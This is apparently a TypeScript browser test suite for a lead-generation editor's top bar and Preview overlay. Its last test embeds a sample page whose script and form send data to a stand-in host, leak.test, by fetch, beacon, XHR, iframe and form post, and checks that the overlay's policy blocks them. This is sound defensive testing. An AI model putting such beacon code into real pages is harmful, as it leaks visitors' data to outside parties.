// P07 WI-01 and WI-14a: the behaviours of the Studio's top bar and its Preview overlay that the design checks
// (tools/p07/checks/WI-01.cjs, WI-14a.cjs) do not hold. The real editor in Chromium over a fresh in-memory database;
// every request of the page is answered here, so nothing leaves this machine.
//   Top bar   the unsaved mark moves nothing; Save is pressed where it stood; a section no quote uses; ⋯ takes an entry.
//   Overlay   the keyboard stays inside and goes back; a page that cannot be drawn says so; the theme's name; the drawn
//             page has the device's height and sends nothing.
// The saved event (section and revision beside the body): inspector-engine-studio-hook.test.ts.
import { existsSync } from "node:fs";
import { chromium, type Browser, type Page } from "playwright";
import { afterAll, afterEach, beforeAll, describe, expect, it } from "vitest";
import admin from "../src/admin/router";
import { makeKvStub } from "./helpers/leadgen-analytics-harness";
import { createDb, env, hasSqlite, type SqliteDb } from "./helpers/x06-a2-sqlite";

const ORIGIN = "https://studio.test";
type Obj = Record<string, any>;

describe.skipIf(!hasSqlite || !existsSync(chromium.executablePath()))("the Studio's top bar and Preview", () => {
  let db: SqliteDb, browser: Browser, page: Page, used = "", unused = "", failPages = false;
  let writes: { method: string; path: string; body: string }[] = [];
  let ask: (path: string, init: RequestInit) => Promise<Response>;

  beforeAll(async () => {
    db = createDb();
    const { kv, store } = makeKvStub();
    kv.list = async ({ prefix } = {}) => ({ keys: [...store.keys()].filter(n => n.startsWith(prefix ?? "")).map(name => ({ name })), list_complete: true, cacheStatus: null });
    const bindings = { ...env(db), CACHE: kv };
    ask = async (path, init) => {
      const later: Promise<unknown>[] = [];
      const res = await admin.request(path, init, bindings, { waitUntil: (p: Promise<unknown>) => { later.push(p); }, passThroughOnException() {}, props: {},
        exports: { PublicPage: { purgeTags: async () => ({ success: true, errors: [] }) } } } as never);
      await Promise.all(later);
      return res;
    };
    const send = async (method: string, path: string, body: unknown): Promise<Obj> => {
      const res = await ask(`/api/admin/leadgen${path}`, { method, headers: { "content-type": "application/json" }, body: JSON.stringify(body) });
      const text = await res.text();
      if (!res.ok) throw new Error(`${method} ${path}: ${res.status} ${text.slice(0, 300)}`);
      return JSON.parse(text) as Obj;
    };
    const section = async (section_name: string) => String((await send("POST", "/sections", { section_name, activity: "Sample", vertical: "Sample",
      headline_text: "Sample headline", subheadline_text: null, status: "active", continue_mode: "button", content_json: { components: [
        { type: "QuestionHeadline", question_id: "q_title", bind: "section_headline" }, { type: "ContinueButton", question_id: "q_next", props: { label: "Next" } }] } })).public_id);
    [used, unused] = [await section("Used screen"), await section("Lonely screen")];
    const quote = await send("POST", "/quotes", { quote_name: "Harbour quote", funnel_name: "Harbour funnel", activity: "Sample", verticals: ["Sample"], status: "active" });
    await send("PUT", `/variants/${quote.funnels[0].variants[0].public_id}`, { pages: [{ name: "One", slots: [{ kind: "fixed", section_id: used }] }] });
    browser = await chromium.launch();
  }, 120_000);
  afterEach(async () => { failPages = false; await page?.close(); });
  afterAll(async () => { await browser?.close(); db?.close(); });

  const bar = () => page.locator("[data-studio-topbar]");
  const named = (name: RegExp) => bar().getByRole("button", { name }).locator("visible=true").first();
  const open = async (id: string, width: number) => {
    page = await browser.newPage({ viewport: { width, height: 900 } });
    page.setDefaultTimeout(8_000);
    writes = [];
    page.on("dialog", d => { d.accept().catch(() => {}); });
    await page.route("**/*", async route => {
      const req = route.request(), url = new URL(req.url());
      if (url.origin !== ORIGIN || !url.pathname.includes("/admin/leadgen/")) return route.abort();
      if (req.method() !== "GET") writes.push({ method: req.method(), path: url.pathname, body: req.postData() ?? "" });
      if (failPages && req.method() !== "GET" && /\/preview$/.test(url.pathname)) return route.fulfill({ status: 500, contentType: "application/json", body: '{"error":"no"}' });
      const res = await ask(url.pathname + url.search, { method: req.method(), headers: req.headers(), body: req.postData() ?? undefined });
      await route.fulfill({ status: res.status, contentType: res.headers.get("content-type") ?? "text/plain", body: Buffer.from(await res.arrayBuffer()) });
    });
    await page.goto(`${ORIGIN}/admin/leadgen/sections/${id}/edit`);
    await bar().getByText(/^used in \d+ quotes?$/i).waitFor();
    // The bar stands still: its chips are filled in after the page has loaded.
    let last = "", same = 0;
    for (let i = 0; i < 80 && same < 5; i++) {
      const now = await bar().evaluate(el => JSON.stringify([...(el as any).querySelectorAll("*")].map((e: any) => { const b = e.getBoundingClientRect(); return [b.x, b.y, b.width]; })));
      same = now === last ? same + 1 : 0;
      last = now;
      await page.waitForTimeout(50);
    }
  };
  const nameField = () => bar().locator('input:not([type="hidden"]),textarea,[contenteditable="true"]').locator("visible=true").first();
  /** The cursor behind the name's last letter. By script: the End key scrolls the page on a Mac. */
  const atTheEnd = () => nameField().evaluate(el => {
    const field = el as any, view = globalThis as any;
    field.focus();
    if (field.setSelectionRange) field.setSelectionRange(field.value.length, field.value.length);
    else view.getSelection().selectAllChildren(field), view.getSelection().collapseToEnd();
  });
  const places = async () => {
    const box = async (l: ReturnType<typeof nameField>) => { const b = await l.boundingBox(); if (!b) throw new Error("not drawn"); return b; };
    return { name: await box(nameField()), status: await box(bar().getByText(/^(active|draft)$/i).first()), usage: await box(bar().getByText(/^used in \d+ quotes?$/i)), save: await box(named(/^Save$/)) };
  };
  /** Everything small that is drawn in the bar, to see the unsaved mark come. */
  const drawn = () => bar().evaluate(el => [...(el as any).querySelectorAll("*")].filter((e: any) => { const b = e.getBoundingClientRect(); return e.checkVisibility({ visibilityProperty: true, opacityProperty: true }) && b.width > 0 && b.height > 0; }).length);

  describe.each([1280, 375])("top bar at %i", width => {
    it("one typed letter moves nothing but by the name's own growth", async () => {
      await open(used, width);
      await atTheEnd();
      const before = await places(), marks = await drawn();
      await page.keyboard.type("m");
      await expect.poll(drawn, { message: "the unsaved mark appears" }).toBeGreaterThan(marks);
      const after = await places(), grown = Math.max(0, after.name.width - before.name.width);
      expect(Math.abs(after.name.x - before.name.x), "the name").toBeLessThanOrEqual(1);
      for (const chip of ["status", "usage"] as const) {
        const moved = after[chip].x - before[chip].x;
        expect(moved, `${chip} moved ${moved} px, the name grew ${grown} px`).toBeGreaterThanOrEqual(-1);
        expect(moved, `${chip} moved ${moved} px, the name grew ${grown} px`).toBeLessThanOrEqual(grown + 1);
      }
      expect(Math.abs(after.save.x - before.save.x), "Save").toBeLessThanOrEqual(1);
      for (const key of ["name", "status", "usage", "save"] as const) expect(Math.abs(after[key].y - before[key].y), `${key} up or down`).toBeLessThanOrEqual(1);
    }, 60_000);

    it("Save is pressed at the place it had before the letter", async () => {
      await open(used, width);
      const stored = () => (db.prepare("SELECT section_name AS name FROM leadgen_sections WHERE public_id = ?").get(used) as Obj).name as string;
      const was = stored(), { save } = await places();
      await atTheEnd();
      await page.keyboard.type("m");
      await page.mouse.click(save.x + save.width / 2, save.y + save.height / 2);
      await expect.poll(stored, { timeout: 8_000 }).toBe(`${was}m`);
      expect(writes.filter(w => w.method === "PATCH")).toHaveLength(1);
    }, 60_000);

    it("a section no quote uses says so, on the chip and in its list", async () => {
      await open(unused, width);
      await bar().getByText(/^used in 0 quotes$/i).click();
      const list = page.getByText(/no quote uses this section/i).locator("visible=true").first();
      await list.waitFor();
      const words = await page.locator("body").innerText();
      expect(words).not.toContain("Harbour");
      expect(words, "and nothing is locked").toMatch(/nothing is locked/i);
    }, 60_000);

    it("⋯ takes an entry from another part of the Studio, and pressing it opens that part once", async () => {
      await open(used, width);
      await page.evaluate(() => {
        const w = globalThis as any;
        w.p07opened = 0;
        w.__studio.more.add({ id: "p07-try", label: "Try this", open: () => { w.p07opened++; } });
      });
      const entry = page.getByRole("button", { name: "Try this", exact: true });
      expect(await entry.isVisible(), "not before ⋯ is pressed").toBe(false);
      await bar().getByText("⋯", { exact: true }).locator("visible=true").first().click();
      await entry.click();
      expect(await page.evaluate(() => (globalThis as any).p07opened)).toBe(1);
    }, 60_000);
  });

  const overlay = () => page.getByRole("dialog", { name: "Preview" });
  const focusIsInside = () => overlay().evaluate(el => (el as any).contains((globalThis as any).document.activeElement));
  const focused = () => page.evaluate(() => { const e = (globalThis as any).document.activeElement; return (e?.innerText || e?.getAttribute("aria-label") || e?.tagName || "nothing").trim().slice(0, 60) as string; });

  it("Preview by keyboard: focus goes in, Tab stays in both ways, and × and Esc bring it back to ▶ Preview", async () => {
    await open(used, 1280);
    const show = named(/Preview$/), out: string[] = [];
    for (const how of ["Escape", "×"]) {
      await show.focus();
      await page.keyboard.press("Enter");
      await overlay().waitFor();
      expect(await focusIsInside(), "on opening").toBe(true);
      await overlay().locator("iframe").nth(1).waitFor();
      for (const key of ["Tab", "Shift+Tab"]) for (let i = 1; i <= 12; i++) {
        await page.keyboard.press(key);
        if (!(await focusIsInside())) { out.push(`${key} ${i} went to "${await focused()}"`); break; }
      }
      if (how === "Escape") await page.keyboard.press("Escape");
      else { await overlay().getByRole("button", { name: /^(×|Close)$/ }).focus(); await page.keyboard.press("Enter"); }
      await overlay().waitFor({ state: "hidden" });
      expect(await show.evaluate(el => el === (globalThis as any).document.activeElement), `after ${how} the focus is on "${await focused()}"`).toBe(true);
    }
    expect(out).toEqual([]);
  }, 90_000);

  it("a page that cannot be drawn leaves a note, not an empty frame", async () => {
    await open(used, 1280);
    failPages = true;
    await named(/Preview$/).click();
    await overlay().getByText(/could not|couldn't|can't|cannot/i).locator("visible=true").first().waitFor();
    expect(await overlay().locator("iframe").locator("visible=true").count()).toBe(0);
  }, 60_000);

  // ---- the two functions behind the overlay ------------------------------------------------------------------------------
  const MODULE = "../src/admin/leadgen/studio/preview-overlay";
  const functions = async () => await import(/* @vite-ignore */ MODULE) as {
    quoteThemeName(funnel: Obj | undefined, version: Obj | undefined, themes: { id: string; name: string }[]): string;
    overlayDocument(html: string, height: number): string;
  };

  it("a quote's theme in the list: its version's, else its funnel's, else its own colours, else Navy (default)", async () => {
    const { quoteThemeName } = await functions();
    const themes = [{ id: "a", name: "Lantern" }, { id: "b", name: "Harbour" }];
    const funnel = { theme_json: { theme_id: "a", version: 2 } }, version = { frame_overrides_json: { theme_id: "b" } };
    expect(quoteThemeName(funnel, version, themes)).toBe("Harbour");
    expect(quoteThemeName(funnel, { frame_overrides_json: {} }, themes)).toBe("Lantern");
    expect(quoteThemeName({ theme_json: { roles: { accent: "#123456" } } }, undefined, themes)).toBe("own theme");
    for (const nothing of [undefined, {}, { theme_json: null }, { theme_json: {} }, { theme_json: { version: 2 } }]) expect(quoteThemeName(nothing, undefined, themes)).toBe("Navy (default)");
  });

  it("the drawn page has the device's height in every unit, wherever its own frame grows to", async () => {
    const { overlayDocument } = await functions();
    const units = ["vh", "svh", "lvh", "dvh"];
    const html = `<!doctype html><html><head><style>${units.map(u => `#${u}{height:50${u}}`).join("")}#half{height:12.5vh}</style></head><body>`
      + `${units.map(u => `<div id="${u}"></div><div id="in-${u}" style="height:100${u}"></div>`).join("")}<div id="half"></div><p>Costs 100vh</p></body></html>`;
    page = await browser.newPage({ viewport: { width: 390, height: 3000 } }); // the frame has grown past the phone
    await page.setContent(overlayDocument(html, 844));
    const heights = await page.evaluate(() => Object.fromEntries([...(globalThis as any).document.querySelectorAll("div[id]")].map((e: any) => [e.id, e.getBoundingClientRect().height])));
    expect(heights).toEqual({ ...Object.fromEntries(units.flatMap(u => [[u, 422], [`in-${u}`, 844]])), half: 105.5 });
    expect(await page.locator("p").innerText(), "words are not touched").toBe("Costs 100vh");
  }, 30_000);

  it("the drawn page sends nothing: no request, no beacon, no form, no page inside it", async () => {
    const { overlayDocument } = await functions();
    const html = `<!doctype html><html><head></head><body><form id="f" action="https://leak.test/form" method="post"><input name="a" value="1"></form>
      <iframe src="https://leak.test/frame"></iframe><script>
      fetch("https://leak.test/fetch",{mode:"no-cors"}).catch(function(){});
      try{navigator.sendBeacon("https://leak.test/beacon","x")}catch(e){}
      try{var x=new XMLHttpRequest();x.open("POST","https://leak.test/xhr");x.send("1")}catch(e){}
      setTimeout(function(){document.getElementById("f").submit()},200);</script></body></html>`;
    const sent = async (doc: string) => {
      page = await browser.newPage();
      const seen = new Set<string>();
      await page.route("**/*", route => {
        const url = new URL(route.request().url());
        if (url.origin === ORIGIN) return route.fulfill({ contentType: "text/html", body: "<!doctype html><body></body>" });
        seen.add(url.pathname);
        return route.abort();
      });
      await page.goto(ORIGIN);
      // As the overlay holds it: scripts only, forms allowed here so that the page's own policy must stop them.
      await page.evaluate(srcdoc => { const w = globalThis as any, f = w.document.createElement("iframe"); f.setAttribute("sandbox", "allow-scripts allow-forms"); f.srcdoc = srcdoc; w.document.body.append(f); }, doc);
      await page.waitForTimeout(1_000);
      await page.close();
      return [...seen].sort();
    };
    expect(await sent(html), "without the policy it does send").toEqual(expect.arrayContaining(["/beacon", "/fetch", "/form", "/frame", "/xhr"]));
    expect(await sent(overlayDocument(html, 844))).toEqual([]);
  }, 30_000);
});
